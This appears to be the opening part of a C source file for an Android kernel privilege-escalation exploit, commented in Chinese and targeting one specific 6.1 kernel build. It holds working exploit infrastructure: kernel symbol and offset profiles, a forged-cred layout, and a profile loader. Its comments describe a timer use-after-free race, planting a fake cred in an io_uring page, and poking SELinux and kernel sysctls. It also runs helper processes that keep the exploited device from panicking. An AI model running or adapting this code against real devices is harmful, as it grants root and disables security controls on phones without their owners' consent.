#define _GNU_SOURCE 1

#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <ifaddrs.h>
#include <inttypes.h>
#include <net/if.h>
#include <netinet/in.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <sys/ioctl.h>
#include <linux/io_uring.h>
#include <termios.h>
#include <time.h>
#include <unistd.h>

/* 所有运行时日志统一放这个目录下（没有就创建，被同名文件占了就换 .1~.9）。
 * 不能叫 /data/local/tmp/98260——那正是二进制自己的部署路径，会被当成文件。 */
#define LOG_DIR_DEFAULT "/data/local/tmp/98260-logs"
static char g_log_dir[256] = LOG_DIR_DEFAULT;

static void log_path(char *buf, size_t sz, const char *name)
{
    snprintf(buf, sz, "%s/%s", g_log_dir, name);
}

/* ---- 平台兜底：让同一个文件在 bionic 与 glibc 下都能编译 ---------------- */
#ifndef F_SETPIPE_SZ
#define F_SETPIPE_SZ 1031
#endif
#ifndef WNOWAIT
#define WNOWAIT 0x01000000
#endif
#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif
#ifndef SOCK_CLOEXEC
#define SOCK_CLOEXEC 0
#endif
#ifndef SYS_memfd_create
# ifdef __NR_memfd_create
#  define SYS_memfd_create __NR_memfd_create
# endif
#endif
#ifndef SYS_io_setup
# ifdef __NR_io_setup
#  define SYS_io_setup __NR_io_setup
# endif
#endif
#ifndef SYS_io_destroy
# ifdef __NR_io_destroy
#  define SYS_io_destroy __NR_io_destroy
# endif
#endif
#ifndef SYS_io_uring_setup
# ifdef __NR_io_uring_setup
#  define SYS_io_uring_setup __NR_io_uring_setup
# else
#  define SYS_io_uring_setup 425
# endif
#endif
#ifndef IORING_SETUP_CQE32
#define IORING_SETUP_CQE32 (1U << 11)
#endif
/* pty 控制终端 ioctl：bionic/glibc 头文件位置不一，兜底避免编译失败 */
#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif
#ifndef TIOCSWINSZ
#define TIOCSWINSZ 0x5414
#endif
#ifndef TIOCGWINSZ
#define TIOCGWINSZ 0x5413
#endif
#ifndef TIOCGPTN
#define TIOCGPTN 0x80045430
#endif
#ifndef TIOCSPTLCK
#define TIOCSPTLCK 0x40045431
#endif

/* ==========================================================================
 * [0] 内核画像（profile）
 * 编译期绑定一份 devices/<内核版本>/target.h（含 VA_BITS）。所有内核地址
 * 都是「静态链接地址」，运行时必须 slide_addr(link) = link + g_slide
 * 才是本次启动的真实地址。
 * ========================================================================== */
struct profile {
    char    release[128];
    uint64_t page_offset;       /* 线性映射基址 PAGE_OFFSET */
    uint64_t timer_link;        /* do_timer_create + 0xA8（k_itimer 分配 call site） */
    uint64_t cred_link;         /* prepare_creds + 0x24（cred 分配 call site） */
    uint64_t selinux_link;      /* selinux_enforcing 静态地址 */
    uint64_t init_cred_link;    /* init_cred 静态地址（画像兼容字段，当前写0路径不使用）*/
    uint64_t user_ns;           /* init_user_ns */
    uint64_t root_user;         /* root_user */
    uint64_t groups;            /* init_groups */
    uint64_t ucounts;           /* init_ucounts */
    uint64_t task_alloc_link;   /* copy_process 里 task_struct 分配的 call site，0=未知 */
    /* --poke 的三个符号目标。0 表示这份画像没带（老版本生成的文件、或者
     * devices/<release>/target.h 里本来就没取这几个符号），此时只在
     * 「当前画像就是编译表那份」时回退表里的值，否则拒绝写。 */
    uint64_t kptr_link;         /* kptr_restrict */
    uint64_t paranoid_link;     /* sysctl_perf_event_paranoid（写时向下取 8 字节槽） */
    uint64_t panic_link;        /* panic_on_oops */
    uint32_t task_cred;         /* task_struct 内 ->cred 指针的偏移 */
    uint32_t task_struct_size;  /* sizeof(struct task_struct)，BTF 下界 */
    uint32_t kitimer_node;      /* k_itimer 内悬挂节点(timerqueue/rb node)的偏移 */
    uint64_t kitimer_size;      /* sizeof(struct k_itimer)，raw trace 的过滤键 */
    /* 伪造 struct cred 的字段布局（blob v4 / BTF） */
    uint32_t cred_size, cred_uid;
    uint32_t cred_cap_inh, cred_cap_perm, cred_cap_eff, cred_cap_bset, cred_cap_amb;
    uint32_t cred_off_security, cred_off_user, cred_off_user_ns;
    uint32_t cred_off_ucounts, cred_off_groups;
};

/* ---- 目标偏移表：devices/<内核版本>/target.h ------------------------------
 * 偏移表不在这个文件里。每个内核版本一份，放在
 *
 *     devices/<release>/target.h
 *
 * 编译时选（native-posix/Makefile）：
 *
 *     make devices=6.1.134                          # 前缀匹配 devices/ 下的目录
 *     make devices=6.1.134-android14-11-o-g5b336363ebad
 *
 * 手写编译可直接给 -DTARGET_HEADER='"/abs/path/target.h"'；不给就用下面这个
 * 默认（当前目录里要有 devices/）。
 *
 * 选错表的后果不是「跑不起来」，而是把另一代内核的 .data 地址写到这一代上，
 * 所以 main() 启动时会拿 uname 与 TARGET_RELEASE 比一次 major.minor，对不上
 * 直接拒绝执行——只有 --force-release 能压过去（厂商改过 release 串时用）。
 */
#ifndef TARGET_HEADER
#define TARGET_HEADER "devices/6.1.134-android14-11-o-g5b336363ebad/target.h"
#endif
#include TARGET_HEADER

static const struct profile TARGET_PROFILE = {
    .release           = TARGET_RELEASE,
    .page_offset       = TARGET_PAGE_OFFSET,
    .timer_link        = TARGET_TIMER_LINK,
    .cred_link         = TARGET_CRED_LINK,
    .selinux_link      = TARGET_SELINUX_LINK,
    .init_cred_link    = TARGET_INIT_CRED_LINK,
    .user_ns           = TARGET_USER_NS,
    .root_user         = TARGET_ROOT_USER,
    .groups            = TARGET_GROUPS,
    .ucounts           = TARGET_UCOUNTS,
    .task_alloc_link   = TARGET_TASK_ALLOC_LINK,
    .kptr_link         = TARGET_KPTR_LINK,
    .paranoid_link     = TARGET_PARANOID_LINK,
    .panic_link        = TARGET_PANIC_LINK,
    .task_cred         = TARGET_TASK_CRED,
    .task_struct_size  = TARGET_TASK_STRUCT_SIZE,
    .kitimer_node      = TARGET_KITIMER_NODE,
    .kitimer_size      = TARGET_KITIMER_SIZE,
    .cred_size         = TARGET_CRED_SIZE,
    .cred_uid          = TARGET_CRED_UID,
    .cred_cap_inh      = TARGET_CRED_CAP_INH,
    .cred_cap_perm     = TARGET_CRED_CAP_PERM,
    .cred_cap_eff      = TARGET_CRED_CAP_EFF,
    .cred_cap_bset     = TARGET_CRED_CAP_BSET,
    .cred_cap_amb      = TARGET_CRED_CAP_AMB,
    .cred_off_security = TARGET_CRED_OFF_SECURITY,
    .cred_off_user     = TARGET_CRED_OFF_USER,
    .cred_off_user_ns  = TARGET_CRED_OFF_USER_NS,
    .cred_off_ucounts  = TARGET_CRED_OFF_UCOUNTS,
    .cred_off_groups   = TARGET_CRED_OFF_GROUPS,
};

/* 当前生效画像：编译进来的那份（devices/<release>/target.h），运行时不变。 */
static struct profile P;

/* ==========================================================================
 * 运行时自动画像：/data/local/tmp/98260/profile.conf
 *
 * 不开放任何命令行开关。app 侧用同仓库的 bootimg_to_profile 从本地
 * boot.img 生成 HOCON 后放到固定路径；这里启动时自动读取并覆盖编译表，
 * release 必须与运行内核完全一致（由 profile_check_release 校验）。
 * ========================================================================== */
static int g_profile_loaded;

static const char *profile_key_alias(const char *key)
{
    static const struct { const char *from, *to; } tbl[] = {
        { "cred_cap_inheritable", "cred_cap_inh" },
        { "cred_cap_permitted",   "cred_cap_perm" },
        { "cred_cap_effective",   "cred_cap_eff" },
        { "cred_cap_ambient",     "cred_cap_amb" },
        { "cred_security",        "cred_off_security" },
        { "cred_user_ns",         "cred_off_user_ns" },
        { "cred_ucounts",         "cred_off_ucounts" },
        { "cred_user",            "cred_off_user" },
        { "cred_groups",          "cred_off_groups" },
        { "kptr_restrict",        "kptr_link" },
        { "perf_event_paranoid",  "paranoid_link" },
        { "sysctl_perf_event_paranoid", "paranoid_link" },
        { "panic_on_oops",        "panic_link" },
    };
    for (size_t i = 0; i < sizeof(tbl) / sizeof(tbl[0]); i++)
        if (!strcmp(key, tbl[i].from)) return tbl[i].to;
    return key;
}

static int profile_apply_key(struct profile *pp, const char *key, uint64_t v)
{
    key = profile_key_alias(key);
#define SETU64(f) if (!strcmp(key, #f)) { pp->f = v; return 0; }
#define SETU32(f) if (!strcmp(key, #f)) { pp->f = (uint32_t)v; return 0; }
    SETU64(page_offset); SETU64(timer_link); SETU64(cred_link);
    SETU64(selinux_link); SETU64(init_cred_link); SETU64(user_ns); SETU64(root_user);
    SETU64(groups); SETU64(ucounts); SETU64(task_alloc_link);
    SETU64(kptr_link); SETU64(paranoid_link); SETU64(panic_link);
    SETU64(kitimer_size);
    SETU32(task_cred); SETU32(task_struct_size); SETU32(kitimer_node);
    SETU32(cred_size); SETU32(cred_uid);
    SETU32(cred_cap_inh); SETU32(cred_cap_perm); SETU32(cred_cap_eff);
    SETU32(cred_cap_bset); SETU32(cred_cap_amb);
    SETU32(cred_off_security); SETU32(cred_off_user); SETU32(cred_off_user_ns);
    SETU32(cred_off_ucounts); SETU32(cred_off_groups);
#undef SETU64
#undef SETU32
    return -1;
}

static int profile_load_hocon_file(const char *path, struct profile *out)
{
    FILE *f = fopen(path, "r");
    char line[512];
    struct profile tmp;
    int applied = 0;

    if (!f) return -1;
    memset(&tmp, 0, sizeof(tmp));
    while (fgets(line, sizeof(line), f)) {
        char *hash, *slash, *eq, *key, *val, *end;
        hash = strchr(line, '#');   if (hash) *hash = 0;
        slash = strstr(line, "//"); if (slash) *slash = 0;
        eq = strchr(line, '=');
        if (!eq) continue;
        *eq = 0;
        key = line; val = eq + 1;
        while (*key == ' ' || *key == '\t' || *key == '{' || *key == '\n') key++;
        end = key + strlen(key);
        while (end > key && (end[-1] == ' ' || end[-1] == '\t' ||
                            end[-1] == '\n' || end[-1] == '\r')) *--end = 0;
        while (*val == ' ' || *val == '\t' || *val == '"') val++;
        end = val + strlen(val);
        while (end > val && (end[-1] == ' ' || end[-1] == '\t' ||
                            end[-1] == '\n' || end[-1] == '\r' ||
                            end[-1] == ',' || end[-1] == '}' || end[-1] == '"')) *--end = 0;
        if (!*key || !*val) continue;
        if (!strncmp(key, "offset.", 7)) key += 7;
        if (!strcmp(key, "release")) {
            snprintf(tmp.release, sizeof(tmp.release), "%s", val);
            applied++;
            continue;
        }
        if (!strncmp(key, "_", 1)) continue;
        if (profile_apply_key(&tmp, key, strtoull(val, NULL, 0)) == 0)
            applied++;
    }
    fclose(f);
    if (applied < 20) return -2;
    if (!tmp.release[0] || !tmp.page_offset || !tmp.timer_link ||
        !tmp.cred_link || !tmp.selinux_link || !tmp.user_ns ||
        !tmp.root_user || !tmp.groups || !tmp.ucounts ||
        !tmp.task_cred || !tmp.task_struct_size || !tmp.kitimer_node ||
        !tmp.kitimer_size || !tmp.cred_size || !tmp.cred_uid)
        return -3;
    if ((tmp.cred_link >> 32) != (tmp.timer_link >> 32))
        return -4;
    *out = tmp;
    return 0;
}

/* ==========================================================================
 * 日志着色
 * 铁律：只有「给人看」的行着色；所有 \x1e C98260_STATUS 与 C98260_* marker
 * 行永远输出纯文本，绝不掺 ANSI 字节——外部调用方靠这些行解析
 * 进度与结果，被颜色码包住就会解析失败。因此下面 emit_status() 和各
 * C98260_* 行都刻意不经过 clog_line()。
 * 默认 auto：stdout 是 TTY 才上色；重定向到日志文件时自动关闭，落盘日志
 * 与未着色版本逐字节兼容。--color=always|never|auto / NO_COLOR 可覆盖。
 * ========================================================================== */
/* 统一色规范：
 *   正常运行 / 提示 / 警告 / 配置 / 数值 / 耗时 → 黄
 *   成功 / 达成                              → 绿
 *   失败 / 错误                              → 红
 *   利用链步骤（E1/E2/E3… 标记行及其执行段） → 青
 * 青色只用来分隔步骤、方便在长日志里定位，不表示成败；红/绿判据仍优先。
 * marker 行始终裸输出不着色。 */
#define C_RESET   "\033[0m"
#define C_RED     "\033[1;31m"   /* 失败 / 错误 */
#define C_GREEN   "\033[1;32m"   /* 成功 / 达成 */
#define C_YELLOW  "\033[1;33m"   /* 正常运行 / 提示 / 警告 */
#define C_CYAN    "\033[1;36m"   /* 利用链步骤分隔（E1/E2/E3…） */

static int g_color;              /* 最终开关，由 color_apply() 算出 */
static int g_color_mode;         /* 0=auto 1=always 2=never */

/* -v 调试等级：0=常规（输出与早期版本逐字节一致）1=调试 2=详细 3=逐条。
 * 所有 LOG_V* 都是「人读」日志行，绝不包裹 C98260_* / STATUS marker。
 * -v / -vv / -vvv / --verbose=N / env C98260_VERBOSE=N 设置。 */
static int g_verbose = 0;   /* 0=只打主流程；-v/-vv/-vvv 逐级放开 [v1]~[v3] */

static void color_apply(void)
{
    g_color = (g_color_mode == 1) ||
              (g_color_mode == 0 && isatty(STDOUT_FILENO) != 0);
}

static void color_init(void)     /* 读环境变量，再套用 mode */
{
    const char *e = getenv("C98260_COLOR");
    if (e) {
        if (!strcmp(e, "always") || !strcmp(e, "1")) g_color_mode = 1;
        else if (!strcmp(e, "never") || !strcmp(e, "0")) g_color_mode = 2;
        else if (!strcmp(e, "auto")) g_color_mode = 0;
    }
    /* NO_COLOR 是社区通用约定；显式 always 可以压过它 */
    if (g_color_mode != 1 && getenv("NO_COLOR")) g_color_mode = 2;
    color_apply();
}

/* 一条着色日志。格式串里原有的 \n 会被去掉，统一输出成
 * "<颜色>正文<复位>\n"，保证复位码落在换行之前，绝不污染下一行 marker。
 * vasprintf 在 glibc / bionic 下都可用（本文件已定义 _GNU_SOURCE）。 */
static void clog_line(const char *color, const char *fmt, ...)
{
    va_list ap;
    char *buf = NULL;
    int n;
    va_start(ap, fmt);
    n = vasprintf(&buf, fmt, ap);
    va_end(ap);
    if (n < 0 || !buf) return;
    while (n > 0 && buf[n - 1] == '\n') buf[--n] = 0;
    if (g_color) dprintf(STDOUT_FILENO, "%s%s%s\n", color, buf, C_RESET);
    else         dprintf(STDOUT_FILENO, "%s\n", buf);
    free(buf);
}

/* stderr 错误行：同样只在开关打开时加码 */
static void elog(const char *fmt, ...)
{
    va_list ap;
    char *buf = NULL;
    int n;
    va_start(ap, fmt);
    n = vasprintf(&buf, fmt, ap);
    va_end(ap);
    if (n < 0 || !buf) return;
    while (n > 0 && buf[n - 1] == '\n') buf[--n] = 0;
    if (g_color) fprintf(stderr, "%s%s%s\n", C_RED, buf, C_RESET);
    else         fprintf(stderr, "%s\n", buf);
    free(buf);
}

/* 协议行：裸输出、不着色、不走 clog_line()。
 *
 * 铁律：调用方只认固定前缀的协议行取结果，人读日志里
 * 同值的 [slide]/[leak]/[selinux] 行是给人看的 —— 改文案不会影响人，
 * 但会让调用方解析不到、把成功判成失败（曾有一次把
 * printf("C98260_SLIDE=...") 改成了 LOG_LEAK("[slide] ...")，
 * 从此调用方永远拿不到 slide）。因此协议行必须单独占一行、行首就是
 * marker、纯 ASCII、不掺 ANSI。 */
static void marker(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vdprintf(STDOUT_FILENO, fmt, ap);
    va_end(ap);
    dprintf(STDOUT_FILENO, "\n");
    fflush(stdout);
}

#define LOG_INFO(fmt, ...)  clog_line(C_YELLOW, fmt, ##__VA_ARGS__)  /* 正常运行 */
#define LOG_OK(fmt, ...)    clog_line(C_GREEN,  fmt, ##__VA_ARGS__)  /* 成功 */
#define LOG_WARN(fmt, ...)  clog_line(C_YELLOW, fmt, ##__VA_ARGS__)  /* 警告 */
#define LOG_ERR(fmt, ...)   clog_line(C_RED,    fmt, ##__VA_ARGS__)  /* 失败 */
#define LOG_CFG(fmt, ...)   clog_line(C_YELLOW, fmt, ##__VA_ARGS__)  /* 配置 */
#define LOG_LEAK(fmt, ...)  clog_line(C_YELLOW, fmt, ##__VA_ARGS__)  /* 数值 */
#define LOG_DIM(fmt, ...)   clog_line(C_YELLOW, fmt, ##__VA_ARGS__)  /* 次要 */
#define LOG_TIME(fmt, ...)  clog_line(C_YELLOW, fmt, ##__VA_ARGS__)  /* 耗时 */
/* 分级调试日志：等级不够时整条语句被编译优化掉，0 输出、0 副作用 */
#define LOG_V1(fmt, ...) do { if (g_verbose >= 1) clog_line(C_YELLOW, "[v1] " fmt, ##__VA_ARGS__); } while (0)
#define LOG_V2(fmt, ...) do { if (g_verbose >= 2) clog_line(C_YELLOW, "[v2] " fmt, ##__VA_ARGS__); } while (0)
#define LOG_V3(fmt, ...) do { if (g_verbose >= 3) clog_line(C_YELLOW, "[v3] " fmt, ##__VA_ARGS__); } while (0)

/* ==========================================================================
 * 阶段耗时
 * 单调时钟，只写「人读」日志行；C98260_* / STATUS marker 仍是裸输出，不受影响。
 * 用法：进入利用链时 timing_start()；每个阶段前 stage_begin()，完成后
 * stage_done(name, note)；跳过的阶段 stage_skipped(name)；所有出口 finish(rc)
 * 统一打印全程累计。帮助 / --dump-config / 参数错误不进入利用链，不打印耗时。
 * ========================================================================== */
static double now_sec(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}
static double g_run_t0;        /* 全程起点 */
static double g_stage_t0;      /* 当前阶段起点 */
static int    g_timing_armed;  /* 已进入利用链才打印总耗时 */

static void timing_start(void) { g_run_t0 = now_sec(); g_timing_armed = 1; }
static void stage_begin(void)  { g_stage_t0 = now_sec(); }

/* note 传 NULL 表示正常完成；传 "失败"/"未命中，降级" 等则附在括号里 */
static void stage_done(const char *name, const char *note)
{
    double d = now_sec() - g_stage_t0;
    if (note && *note) LOG_TIME("[耗时] %s 用时 %.2f 秒（%s）", name, d, note);
    else               LOG_TIME("[耗时] %s 用时 %.2f 秒", name, d);
}
static void stage_skipped(const char *name)
{ LOG_TIME("[耗时] %s 用时 0.00 秒（已跳过）", name); }

/* 回填失败时留下的僵尸个数。这些 child 的 signal->posix_cputimers 树根
 * 指向已经被 exit_itimers 释放的 k_itimer，只要被 reap 就会在
 * posix_cpu_timers_exit -> rb_next 踩野指针（ramoops 实证）。所以它们
 * 永远不能被 reap，本进程也就永远不能退出 —— 退出 = 过继给 init = 崩。 */
static int g_poison;
/* E3 钉住的 stream pair 数。定义在前面是因为 finish()/hand_off_pins() 在
 * pin 逻辑（5099 行）之前就要用它决定是否把 pin fd 交接出去。真实数组
 * g_pin[MAX_PIN] 仍在原位，这里只需要计数。 */
static int g_npin;

/* ---- 进程命名 ------------------------------------------------------------
 * 跑起来之后 ps 里会同时出现 launcher / keeper / worker / cred_child /
 * race / locker / killer / rootd / netshell / pin 十几种角色，命令行却全是
 * "./98260"，根本分不清哪个能杀、哪个碰了就崩。统一加 "exploit-" 前缀，
 * 两条视图一起改：
 *
 *   comm    /proc/<pid>/comm，ps 默认 NAME 列、top、killall 都看它。
 *           由 PR_SET_NAME 设置，内核上限 15 字节，这里是权威名字。
 *   cmdline /proc/<pid>/cmdline，ps -o args 看它。用 setproctitle 手法
 *           原地重写 argv 区；容量不够时退化为只写前缀，绝不越界踩 environ。
 *
 * 安全性：参数在解析阶段已经 snprintf 进静态缓冲（如 g_keeper_log），
 * 之后没有任何代码再读 argv，重写是安全的。
 * clone(CLONE_VM) 的 helper 共享地址空间，只能改 comm（set_comm），否则会把
 * worker 的 cmdline 一起改掉。
 *
 * 注意 killall <名字> 以后要写 exploit-worker，ps | grep 98260 也要改成
 * ps -A | grep exploit-。 */
#define EXP_NAME_MAX 15
#define EXP_NAME_PREFIX "exploit-"

static char  *g_title_base;   /* argv[0] 起始 */
static size_t g_title_cap;    /* argv[0] .. 最后一个参数末尾的可写字节数 */

static void proc_title_init(int argc, char **argv)
{
    char *end;
    if (argc < 1 || !argv || !argv[0]) return;
    end = argv[argc - 1] + strlen(argv[argc - 1]);
    if (end <= argv[0]) return;
    g_title_base = argv[0];
    g_title_cap  = (size_t)(end - argv[0]);
}

/* 只改 comm（任务级）：clone(CLONE_VM) 的 helper 和 pthread 线程用这个。 */
static void set_comm(const char *role)
{
    char name[EXP_NAME_MAX + 1];
    snprintf(name, sizeof(name), EXP_NAME_PREFIX "%s", role);
    prctl(PR_SET_NAME, name, 0, 0, 0);
}

/* comm + cmdline：真 fork 出来的独立进程用这个。 */
static void set_proc_name(const char *role)
{
    char name[EXP_NAME_MAX + 1];
    size_t n;
    set_comm(role);
    if (!g_title_base || g_title_cap < sizeof(EXP_NAME_PREFIX)) return;
    snprintf(name, sizeof(name), EXP_NAME_PREFIX "%s", role);
    n = strlen(name);
    if (n >= g_title_cap) {
        /* 角色名塞不下就只写前缀，别留半截 "exploit-w" 这种更难看的东西 */
        n = strlen(EXP_NAME_PREFIX);
        if (n >= g_title_cap) return;
    }
    memset(g_title_base, 0, g_title_cap);
    memcpy(g_title_base, name, n);
}

/* 启动时用 "exploit-98260-exp" 重新 exec 一次自己，把 argv[0] 撑到 17 字节，
 * 后面各个角色才塞得下完整名字（否则无参数启动时 argv[0]="./98260" 只有
 * 8 字节，连 "exploit-worker" 都写不进去，cmdline 只能退化成前缀）。
 *
 * 只能在所有快退分支（--exec-ok / --exec-hold / --root-shell）之后调用：
 * 那些进程要么身上挂着已经脏掉的 timer 树，要么是假 cred 宿主，多跑一次
 * execve 会再走一遍 exit_itimers()/凭证路径，绝对不能碰。
 * execv 失败就安静退回原样，只是 cmdline 名字短一点，流程不受影响。 */
static void reexec_prefixed(int argc, char **argv)
{
    char path[512];
    char **na;
    ssize_t n;
    int i;

    if (argc < 1 || !argv || !argv[0]) return;
    if (!strncmp(argv[0], EXP_NAME_PREFIX, strlen(EXP_NAME_PREFIX))) return;
    if (getenv("EXPLOIT_NO_REEXEC")) return;
    n = readlink("/proc/self/exe", path, sizeof(path) - 1);
    if (n <= 0) return;
    path[n] = 0;
    na = calloc((size_t)argc + 1, sizeof(*na));
    if (!na) return;
    na[0] = (char *)"exploit-98260-exp";   /* 17 字节，够写满 15 字节 comm */
    for (i = 1; i < argc; i++) na[i] = argv[i];
    execv(path, na);
    /* 走到这里说明 exec 失败（SELinux 禁 exec /proc、内存不足…），继续跑 */
}

/* ---- 守墓托管（始终开启）-----------------------------------------------
 * 上面的困局只有一个出口：把"僵尸的所有权"转移给一个永不退出的进程，
 * 而不是让跑利用链的进程自己去守。
 *
 * 内核规则：进程退出时，它的子进程（含僵尸）会被 reparent 给"最近的
 * 活着的祖先 subreaper"；subreaper 只要不调 wait，僵尸就永远停在
 * EXIT_ZOMBIE，release_task 永不执行，悬垂定时器树也就永不被遍历。
 *
 * 结构：
 *     launcher（本进程，前台）──fork──> keeper（subreaper，只 pause）
 *                                        └──fork──> worker（跑利用链）
 * launcher 立刻 _exit，调用方马上拿回提示符；worker 收尾后正常退出，
 * 它的僵尸 reparent 给 keeper 而不是 init。
 *
 * 两条铁律：
 *   1. keeper 的 SIGCHLD 必须是 SIG_DFL。显式设 SIG_IGN 会让内核在子进程
 *      退出时直接 reap（POSIX 语义），等于自己按下扳机。
 *   2. keeper 一个字节都不能碰利用链：它不 mmap、不写 tracefs、不 fork
 *      竞态进程，只 pause。这样它的崩溃概率接近 0。
 *
 * 代价：worker 的 stdout 必须落文件（调用方已经拿回终端了），
 *      所以托管模式会把日志重定向到 g_keeper_log。 */
static int  g_keeper;
/* 始终开 keeper（不再有命令行开关）：11-29 那次整机 panic 的死因是 adb
 * 会话断开后 3 个竞态僵尸过继给 init，init 收尸时 rb_next 踩悬垂树
 * （pstore 里 PID:1 pc=rb_next / lr=__rb_change_child 已证实）。
 * 只有 subreaper 能挡这一下，所以固定开启；仅当 fork/prctl 失败时才
 * 退回旧的"主进程原地 pause 守页"兜底路径。 */
static char g_keeper_log[256];   /* ensure_log_dir() 里按实际日志目录填 */

/* 所有利用链出口统一走这里，避免漏打印总耗时 */
static void log_sync(void);
/* keeper 模式下 worker 会在 finish() 里真退出，但 pin fd（g_pin）是 worker
 * 在 E3 阶段建立的：cred_child 在 stage_c 就 fork 了，早于 pin，没继承这些
 * fd；keeper 是 worker 的父进程，父拿不到子后来建的 fd。worker 一退出 fd
 * 全关 -> 假页回 buddy -> 父 cred_child 的 task->cred 还指着它（分叉态，
 * pause 常驻），页被复用覆写后 selinux 读 NULL+4 oops。
 *
 * 所以退出前 fork 一个 pin-holder 子进程，它继承全部 fd（含 g_pin 和
 * g_wake[1]，后者让 cred_child 继续阻塞而不是拿 EOF 去 _exit put 假页），
 * 然后 pause 常驻。它的 cred 是从 worker 复制的正常 cred（uid=2000，没被
 * 伪造），退出也不会 put 假页；timer 树干净，被 SIGKILL 也不会 rb_next panic。 */
static char g_pin_pid_file[256];  /* ensure_log_dir() 里填 */

/* io_uring ring buffer 假 cred 页（替代把假 cred 塞进 skb 数据页）：
 * ring buffer 由 io_pages_map() 分配 order-1 连续页并直接映射到内核线性区，
 * 用户态 mmap 后可以随时改页内数据；我们把假 cred 放在 ring 元数据之后的
 * padding 里，task->cred 指向它。ring fd 在 stage_c fork cred_child 之前
 * 建立，所以 cred_child 及其 settle 子进程天然继承 fd：即使主进程/pin-holder
 * 退出，页也由 cred_child 自己钉住，不再依赖 worker 的 pin-holder 存活。 */
static int            g_uring_fd = -1;
static unsigned char *g_uring_map;
static size_t         g_uring_map_len;
static unsigned char *g_uring_cred_user;
static unsigned         g_uring_cred_off;
static unsigned         g_uring_blob_off;
static uint64_t       g_uring_page_kva;
static uint64_t       g_uring_cred_kva;
static int            g_uring_ready;
static int            g_uring_blocked;      /* Permissive 后仍建 ring 失败：禁止回退旧 skb 页 */
static pid_t          g_uring_holder_pid = -1;
static int            g_uring_fill_cred(uint64_t node_kva, int during_plant);

/* pin-holder 的存活判据要能被脚本读到：ps 里 "exploit-pin" 与 ps -A 的
 * NAME 截断、以及别的 exploit-* 角色混在一起，grep 容易错判。写一个 pid
 * 文件（.tmp + rename 原子替换），外部 `kill -0 $(cat ...)` 就知道它是死是活。 */
static void pin_write_pid(void)
{
    char tmp[320];
    FILE *f;
    snprintf(tmp, sizeof(tmp), "%s.tmp", g_pin_pid_file);
    f = fopen(tmp, "w");
    if (!f) return;
    fprintf(f, "%d\n", (int)getpid());
    fclose(f);
    if (rename(tmp, g_pin_pid_file) != 0) unlink(tmp);
}

/* 心跳：pin-holder 在 pause 里等不来任何东西，日志里看不出它是活着还是被
 * lmkd 挑走了。60 秒一行，成本可忽略，出问题时从最后一行的 pid/时间反查。 */
static void pin_beat(int sig)
{
    (void)sig;
    LOG_INFO("[pin] 心跳 pid=%d，仍在托住假页与 pin fd", (int)getpid());
    log_sync();
    alarm(60);
}

static void hand_off_pins(void)
{
    pid_t p;
    if (g_npin <= 0 && (g_uring_fd < 0 || g_uring_holder_pid > 0)) return;
    p = fork();
    if (p < 0) {
        LOG_WARN("[pin] pin-holder fork 失败 errno=%d：worker 退出后假页可能回 buddy",
                 errno);
        return;
    }
    if (p > 0) {
        LOG_INFO("[pin] pin-holder 已在交接中（中间层 pid=%d），"
                 "%d 对 pin fd%s 转给脱离会话的常驻进程，活着的 pid 见 %s",
                 (int)p, g_npin, g_uring_fd >= 0 ? " + io_uring fd" : "",
                 g_pin_pid_file);
        return;
    }
    /* 二次 fork：让 pin-holder 的父直接是 init。worker 随后退出时不再有任何
     * 父子关系牵连（PR_SET_PDEATHSIG 不跨 fork 继承，但 reparent 的窗口里
     * worker 仍是唯一父，任何 kill/lmkd 判定都会先经过它），中间层立刻退场。
     * 之前单层 fork + setsid 的那版在这台机器上没能活下来，原因未见日志，
     * 多一层是零成本的保险。 */
    {
        pid_t g = fork();
        if (g > 0) _exit(0);
        if (g < 0)
            LOG_WARN("[pin] 二次 fork 失败 errno=%d：退回单层，父仍是 worker",
                     errno);
    }
    setsid();
    set_proc_name("pin");
    pin_write_pid();
    signal(SIGHUP,  SIG_IGN);
    signal(SIGINT,  SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    /* 不能继承 keeper 的 keeper_quit：g_poison==0 时主进程会给父 keeper
     * 发 SIGUSR1 让它收工，pin-holder 若继承同一个 handler 会跟着退出，
     * 假页随即回 buddy。显式设 IGN 断开这条。 */
    signal(SIGUSR1, SIG_IGN);
    signal(SIGALRM, pin_beat);
    alarm(60);
    /* 父不是 init：keeper 是 subreaper，孤儿会先过继给它。这也意味着
     * keeper 一旦退出，pin-holder 才会真正落到 init 名下。 */
    LOG_INFO("[pin] 已脱离会话并常驻 pid=%d（孤儿层归 keeper 托管），托住 %d 对 pin fd",
             (int)getpid(), g_npin);
    log_sync();
    for (;;) pause();
}

static int finish(int rc)
{
    fprintf(stderr, "[done] rc=%d\n", rc);
    fflush(stderr);
    if (g_timing_armed)
        LOG_TIME("[耗时] 全程累计用时 %.2f 秒", now_sec() - g_run_t0);
    /* 本进程即将退出的两条路径（keeper 模式、或没留僵尸）都要先把 pin fd
     * 交接给一个常驻子进程，否则 E3 钉住的假页会随 fd 关闭回 buddy，而
     * 父 cred_child 的 task->cred 仍指着它。!keeper 且 g_poison>0 时本进程
     * 会 pause 不退出，pin 仍在手里，不用交接。 */
    if (g_keeper || g_poison == 0)
        hand_off_pins();
    /* 走到这里之前如果有一轮回填失败，僵尸还挂在那里没 reap。
     * 本进程退出 = 僵尸过继给 init = init 的 wait4 在
     * release_task -> posix_cpu_timers_exit -> rb_next 上踩野指针。
     * 与其把设备送进 panic，不如停在这里。 */
    /* 托管模式下若一个僵尸都没留下（例如 leak_task 就失败了），通知 keeper
     * 收工，别白挂一个"必须重启才清得掉"的进程。动过竞态的路径不会走到
     * 这里之外——那时 g_poison>0，keeper 必须继续守。 */
    if (g_keeper && g_poison == 0) kill(getppid(), SIGUSR1);
